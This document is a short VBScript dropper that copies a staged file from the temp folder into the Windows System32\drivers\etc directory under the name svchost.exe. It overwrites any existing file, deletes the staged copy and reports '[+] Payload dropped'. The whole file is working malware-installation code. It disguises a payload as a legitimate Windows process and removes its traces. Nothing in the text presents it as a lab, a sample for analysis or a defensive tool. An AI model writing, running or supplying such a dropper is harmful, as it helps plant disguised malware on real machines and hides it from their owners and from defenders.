Option Explicit

Const STAGING_FILE = "%TEMP%\svchost.tmp"
Const DEST_FOLDER = "C:\Windows\System32\drivers\etc\"
Const DEST_FILE = "svchost.exe"

Dim objShell, objFSO, objStream, strStaging, strFullPath
Set objShell = CreateObject("WScript.Shell")
Set objFSO = CreateObject("Scripting.FileSystemObject")

strStaging = objShell.ExpandEnvironmentStrings(STAGING_FILE)
strFullPath = DEST_FOLDER & DEST_FILE

If Not objFSO.FileExists(strStaging) Then
    WScript.Echo "[!] Staged payload not found: " & strStaging
    WScript.Quit(2)
End If

Set objStream = CreateObject("ADODB.Stream")
objStream.Type = 1
objStream.Open
objStream.LoadFromFile strStaging
objStream.SaveToFile strFullPath, 2   ' overwrite if present
objStream.Close

objFSO.DeleteFile strStaging, True

WScript.Echo "[+] Payload dropped to " & strFullPath
